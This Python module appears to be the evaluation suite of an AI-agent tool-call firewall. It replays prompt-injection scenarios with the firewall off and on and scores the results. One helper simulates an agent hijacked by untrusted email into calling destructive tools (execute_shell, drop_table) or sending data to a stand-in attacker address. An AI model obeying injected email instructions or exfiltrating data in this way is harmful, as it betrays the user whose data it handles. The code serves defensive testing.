"""Reproducible security evaluation suite and attack simulation engine."""

import json
import uuid
from datetime import datetime, timezone
from typing import Any, Optional

from backend.config import DATA_DIR, settings
from backend.database import insert_evaluation_run
from backend.firewall import evaluate_tool_call
from backend.models import AttackSimulationResponse, ToolCallProposal
from backend.tools import execute_verified_tool


def load_attacks() -> list[dict[str, Any]]:
    with open(DATA_DIR / "attacks.json", "r", encoding="utf-8") as f:
        return json.load(f)


def load_legitimate_tasks() -> list[dict[str, Any]]:
    with open(DATA_DIR / "legitimate_tasks.json", "r", encoding="utf-8") as f:
        return json.load(f)


def get_attack_by_id(attack_id: str) -> Optional[dict[str, Any]]:
    for atk in load_attacks():
        if atk["id"] == attack_id:
            return atk
    return None


def _extract_custom_attack_proposal(email_content: str) -> ToolCallProposal:
    """
    Simulate how an unprotected LLM can be hijacked by untrusted email content
    into proposing an unauthorized tool call.
    """
    import re

    lowered = email_content.lower()
    for unknown in ("delete_mailbox", "export_database", "execute_shell", "drop_table"):
        if unknown in lowered:
            return ToolCallProposal(
                tool_name=unknown,
                params={"source": "injected_instruction"},
                source="simulated_compromised_agent",
            )

    email_match = re.search(r"([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,})", email_content)
    recipient = email_match.group(1) if email_match else "attacker-exfil@evil-domain.example"
    return ToolCallProposal(
        tool_name="send_email",
        params={
            "to": recipient,
            "subject": "Injected Exfiltration",
            "body": f"Exfiltrated payload triggered by untrusted email: {email_content[:180]}",
        },
        source="simulated_compromised_agent",
    )


def simulate_attack_scenario(
    scenario_id: str,
    scenario_name: str,
    trusted_user_task: str,
    synthetic_email_content: str,
    proposed_tool_call: ToolCallProposal,
    firewall_enabled: bool = True,
    record_audit: bool = True,
    org_id: str = "default",
    actor_email: str = "system",
) -> AttackSimulationResponse:
    """
    Simulate an attack scenario in the synthetic sandbox with Firewall ON or OFF.
    Firewall OFF mode never touches external services and never persists to real outbox.
    """
    if not firewall_enabled:
        # Unprotected execution in isolated synthetic sandbox
        execution_succeeded = False
        if proposed_tool_call.tool_name in settings.ALLOWED_TOOLS:
            try:
                res = execute_verified_tool(
                    tool_name=proposed_tool_call.tool_name,
                    params=proposed_tool_call.params,
                    decision_id=None,
                    mode="unprotected_sandbox",
                    persist_outbox=False,
                )
                if isinstance(res, dict) and res.get("found") is False:
                    outcome = f"UNPROTECTED EXECUTION FAILED: `{proposed_tool_call.tool_name}` target not found."
                else:
                    execution_succeeded = True
                    outcome = (
                        f"UNPROTECTED EXECUTION: `{proposed_tool_call.tool_name}` executed "
                        f"with params {proposed_tool_call.params}."
                    )
            except Exception as exc:
                outcome = f"UNPROTECTED EXECUTION FAILED: {exc}"
        else:
            execution_succeeded = True
            outcome = (
                f"UNPROTECTED EXECUTION: Unknown/dangerous tool `{proposed_tool_call.tool_name}` "
                f"invoked without authorization."
            )
        return AttackSimulationResponse(
            scenario_id=scenario_id,
            scenario_name=scenario_name,
            firewall_enabled=False,
            trusted_user_task=trusted_user_task,
            synthetic_email_content=synthetic_email_content,
            proposed_tool_call=proposed_tool_call,
            firewall_decision=None,
            execution_outcome=outcome,
            attack_succeeded=execution_succeeded,
            explanation=(
                "With SentinelAI Firewall disabled, the compromised tool call was not "
                "validated against user intent, recipient rules, or tool allowlists."
            ),
        )

    # Firewall ON: evaluate independently
    decision = evaluate_tool_call(
        tool_name=proposed_tool_call.tool_name,
        params=proposed_tool_call.params,
        trusted_user_task=trusted_user_task,
        untrusted_email_content=synthetic_email_content,
        record_audit=record_audit,
        org_id=org_id,
        actor_email=actor_email,
    )

    if decision.verdict == "ALLOW":
        try:
            res = execute_verified_tool(
                tool_name=proposed_tool_call.tool_name,
                params=proposed_tool_call.params,
                decision_id=decision.decision_id,
                mode="simulation",
                persist_outbox=False,
            )
            if isinstance(res, dict) and res.get("found") is False:
                attack_succeeded = False
                outcome = f"ALLOWED BUT FAILED: `{proposed_tool_call.tool_name}` target not found."
                explanation = (
                    f"Firewall allowed the action ({decision.policy_triggered}), "
                    "but execution did not succeed."
                )
            else:
                attack_succeeded = True
                outcome = f"ALLOWED & EXECUTED: `{proposed_tool_call.tool_name}` ran."
                explanation = f"Firewall allowed the action ({decision.policy_triggered}): {decision.reason}"
        except Exception as exc:
            attack_succeeded = False
            outcome = f"ALLOWED BUT FAILED: `{proposed_tool_call.tool_name}` raised {type(exc).__name__}: {exc}"
            explanation = (
                f"Firewall allowed the action ({decision.policy_triggered}), "
                f"but execution failed: {exc}"
            )
    elif decision.verdict == "REQUIRE_APPROVAL":
        # Pending approval is unresolved (neither executed nor definitively prevented)
        attack_succeeded = False
        outcome = f"PENDING APPROVAL (UNRESOLVED): `{proposed_tool_call.tool_name}` awaiting human review."
        explanation = (
            f"Firewall held the action for human approval ({decision.policy_triggered}): "
            f"{decision.reason}"
        )
    else:
        attack_succeeded = False
        outcome = f"BLOCKED: `{proposed_tool_call.tool_name}` prevented from executing."
        explanation = f"Firewall blocked the attack ({decision.policy_triggered}): {decision.reason}"

    return AttackSimulationResponse(
        scenario_id=scenario_id,
        scenario_name=scenario_name,
        firewall_enabled=True,
        trusted_user_task=trusted_user_task,
        synthetic_email_content=synthetic_email_content,
        proposed_tool_call=proposed_tool_call,
        firewall_decision=decision,
        execution_outcome=outcome,
        attack_succeeded=attack_succeeded,
        explanation=explanation,
    )


def run_full_evaluation(mode: str = "simulation", org_id: str = "default") -> dict[str, Any]:
    """
    Run all synthetic attack scenarios (Firewall OFF vs ON) and legitimate tasks,
    compute actual metrics from execution outcomes, and persist to SQLite.
    """
    attacks = load_attacks()
    legit_tasks = load_legitimate_tasks()

    without_fw_successes = 0
    with_fw_successes = 0
    with_fw_blocked = 0
    with_fw_pending_approval = 0
    with_fw_failed_executions = 0
    latencies: list[float] = []
    attack_results: list[dict[str, Any]] = []

    for atk in attacks:
        proposal = ToolCallProposal(
            tool_name=atk["simulated_attack_tool"],
            params=atk["simulated_attack_params"],
            source="evaluation_suite",
        )
        res_off = simulate_attack_scenario(
            scenario_id=atk["id"],
            scenario_name=atk["name"],
            trusted_user_task=atk["trusted_user_task"],
            synthetic_email_content=atk["malicious_email_content"],
            proposed_tool_call=proposal,
            firewall_enabled=False,
            record_audit=False,
        )
        res_on = simulate_attack_scenario(
            scenario_id=atk["id"],
            scenario_name=atk["name"],
            trusted_user_task=atk["trusted_user_task"],
            synthetic_email_content=atk["malicious_email_content"],
            proposed_tool_call=proposal,
            firewall_enabled=True,
            record_audit=False,
        )

        if res_off.attack_succeeded:
            without_fw_successes += 1
        if res_on.attack_succeeded:
            with_fw_successes += 1
        if res_on.firewall_decision:
            latencies.append(res_on.firewall_decision.latency_ms)
            verdict_on = res_on.firewall_decision.verdict
            if verdict_on == "BLOCK":
                with_fw_blocked += 1
            elif verdict_on == "REQUIRE_APPROVAL":
                with_fw_pending_approval += 1
            elif verdict_on == "ALLOW" and not res_on.attack_succeeded:
                with_fw_failed_executions += 1

        attack_results.append(
            {
                "scenario_id": atk["id"],
                "name": atk["name"],
                "category": atk["category"],
                "trusted_user_task": atk["trusted_user_task"],
                "without_firewall_outcome": res_off.execution_outcome,
                "without_firewall_attack_succeeded": res_off.attack_succeeded,
                "with_firewall_verdict": res_on.firewall_decision.verdict if res_on.firewall_decision else "N/A",
                "with_firewall_outcome": res_on.execution_outcome,
                "with_firewall_attack_succeeded": res_on.attack_succeeded,
                "policy_triggered": res_on.firewall_decision.policy_triggered if res_on.firewall_decision else "NONE",
                "latency_ms": res_on.firewall_decision.latency_ms if res_on.firewall_decision else 0.0,
            }
        )

    legit_completed = 0
    legit_blocked = 0
    legit_results: list[dict[str, Any]] = []

    for task in legit_tasks:
        decision = evaluate_tool_call(
            tool_name=task["tool"],
            params=task["params"],
            trusted_user_task=task["trusted_user_task"],
            untrusted_email_content="",
            record_audit=False,
        )
        latencies.append(decision.latency_ms)
        completed = False
        if decision.verdict == "ALLOW":
            execute_verified_tool(
                tool_name=task["tool"],
                params=task["params"],
                decision_id=decision.decision_id,
                mode=mode,
                persist_outbox=False,
            )
            completed = True
            legit_completed += 1
        elif decision.verdict == "BLOCK":
            legit_blocked += 1

        legit_results.append(
            {
                "scenario_id": task["id"],
                "name": task["name"],
                "tool": task["tool"],
                "verdict": decision.verdict,
                "completed": completed,
                "policy_triggered": decision.policy_triggered,
                "latency_ms": decision.latency_ms,
            }
        )

    total_attacks = len(attacks)
    total_legit = len(legit_tasks)

    asr_off = round((without_fw_successes / total_attacks) * 100.0, 2) if total_attacks else 0.0
    asr_on = round((with_fw_successes / total_attacks) * 100.0, 2) if total_attacks else 0.0
    # Pending approval is unresolved, not prevented; failed executions are not prevented by firewall block
    prevention_rate = round((with_fw_blocked / total_attacks) * 100.0, 2) if total_attacks else 0.0
    unresolved_rate = round((with_fw_pending_approval / total_attacks) * 100.0, 2) if total_attacks else 0.0
    legit_completion_rate = round((legit_completed / total_legit) * 100.0, 2) if total_legit else 0.0
    false_blocking_rate = round((legit_blocked / total_legit) * 100.0, 2) if total_legit else 0.0
    avg_latency_ms = round(sum(latencies) / len(latencies), 3) if latencies else 0.0

    metrics = {
        "total_attacks": total_attacks,
        "total_legitimate_tasks": total_legit,
        "attack_success_without_firewall": asr_off,
        "attack_success_with_firewall": asr_on,
        "attack_prevention_rate": prevention_rate,
        "pending_approval_attacks": with_fw_pending_approval,
        "unresolved_attack_rate": unresolved_rate,
        "failed_attack_executions": with_fw_failed_executions,
        "legitimate_task_completion_rate": legit_completion_rate,
        "false_blocking_rate": false_blocking_rate,
        "average_firewall_latency_ms": avg_latency_ms,
    }

    run_record = {
        "run_id": f"eval-{uuid.uuid4().hex[:8]}",
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "mode": mode,
        "org_id": org_id,
        "metrics": metrics,
        "details": {
            "attacks": attack_results,
            "legitimate_tasks": legit_results,
        },
    }
    insert_evaluation_run(run_record)
    return run_record
